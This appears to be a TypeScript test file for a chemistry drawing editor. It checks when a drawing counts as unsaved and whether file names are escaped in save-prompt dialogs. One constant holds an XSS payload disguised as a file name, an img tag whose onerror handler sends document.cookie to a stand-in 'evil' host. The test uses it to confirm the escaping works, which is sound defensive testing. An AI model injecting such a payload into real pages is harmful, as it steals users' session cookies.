import test from 'node:test';
import assert from 'node:assert/strict';

import { Unsaved, askAboutUnsaved, askAboutMolfile } from '../src/unsaved.ts';

/**
 * Whether the drawing in the window is what is on disk. Getting this wrong in
 * one direction is a nuisance -- a question nobody needed -- and in the other
 * it loses a chemist's work, so it errs towards asking.
 */

test('a drawing that has not been touched is not asked about', () => {
  let depth = 0;
  const unsaved = new Unsaved(() => depth);
  assert.equal(unsaved.changed, false);
});

test('an edit makes it changed, and saving makes it not', () => {
  let depth = 0;
  const unsaved = new Unsaved(() => depth);
  depth = 1;
  assert.equal(unsaved.changed, true);
  unsaved.saved();
  assert.equal(unsaved.changed, false);
  depth = 2;
  assert.equal(unsaved.changed, true);
});

test('a file opened into the window counts as what is on disk', () => {
  // Opening pushes an undo step of its own, so the count moves even though
  // nothing has been edited.
  let depth = 7;
  const unsaved = new Unsaved(() => depth);
  depth = 8;
  unsaved.saved();
  assert.equal(unsaved.changed, false);
});

test('undoing back to where it was saved still asks, which is the safe way round', () => {
  // The editor counts steps taken, not where in the history it stands, so an
  // undo does not put the count back. Asking once too often costs a click;
  // not asking costs the drawing.
  let depth = 4;
  const unsaved = new Unsaved(() => depth);
  unsaved.saved();
  depth = 5;
  depth = 6; // the undo is itself a step
  assert.equal(unsaved.changed, true);
});

test('it reads the editor each time rather than keeping a copy', () => {
  let depth = 0;
  let asked = 0;
  const unsaved = new Unsaved(() => { asked++; return depth; });
  const before = asked;
  depth = 3;
  assert.equal(unsaved.changed, true);
  assert.ok(asked > before, 'the editor is asked, not a stale number');
});

/** Enough of a document for a <dialog> to be made and opened. */
function page(): string[] {
  const opened: string[] = [];
  class El {
    tagName: string; className = ''; children: El[] = []; #html = ''; textContent = '';
    returnValue = '';
    constructor(tag: string) { this.tagName = tag; }
    set innerHTML(html: string) { this.#html = html; }
    get innerHTML(): string { return this.#html; }
    // Only the two spans the dialogs fill in; enough to place their text.
    // Always answers, so that a dialog which no longer has the placeholder --
    // because the name went back into the markup -- is still measured on what
    // it put on screen, rather than failing for want of a span.
    querySelector(sel: string): El {
      const span = new El('span');
      this.children.push(span);
      // What a real textContent does: the text is text, so the markup
      // characters in it are escaped rather than parsed.
      const asText = (t: string) =>
        t.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
      Object.defineProperty(span, 'textContent', {
        set: (t: string) => { this.#html = this.#html.replace(`<span class="${sel.slice(1)}"></span>`, asText(t)); },
        get: () => '',
      });
      return span;
    }
    append() {} remove() {} addEventListener() {}
    showModal() { opened.push(this.#html); }
  }
  (globalThis as { document?: unknown }).document = {
    createElement: (tag: string) => new El(tag),
    body: { append: () => {} },
  };
  return opened;
}

const NASTY = 'x"><img src=x onerror="fetch(\'http://evil/\'+document.cookie)">.mol';

test('a file name is put in as text, however it is spelt', () => {
  const opened = page();
  void askAboutUnsaved(NASTY);
  void askAboutMolfile(NASTY, 'arrows and captions');
  assert.equal(opened.length, 2);
  for (const html of opened) {
    assert.ok(!html.includes('<img'), 'a name must never become a tag');
    // The word may appear as text; what must not is a live attribute, which
    // needs a quote the escaping has taken away.
    assert.ok(!html.includes('onerror="'), 'nor a live event handler');
    assert.ok(!/<[a-z]+[^>]*\son[a-z]+=/i.test(html), 'no tag carries a handler');
    // It is still shown, so the chemist knows which file is being asked about.
    assert.ok(html.includes('&lt;img'), 'the name is escaped and shown, not dropped');
    assert.ok(html.includes('.mol'), 'and shown in full');
  }
});

test('an ordinary name still reads as itself', () => {
  const opened = page();
  void askAboutUnsaved('benzene.mol');
  assert.ok(opened[0]!.includes('benzene.mol'), 'the name is shown');
  assert.ok(opened[0]!.includes('Save your changes'));
});

test('no name at all still asks the question', () => {
  const opened = page();
  void askAboutUnsaved(null);
  assert.ok(opened[0]!.includes('this drawing'));
});
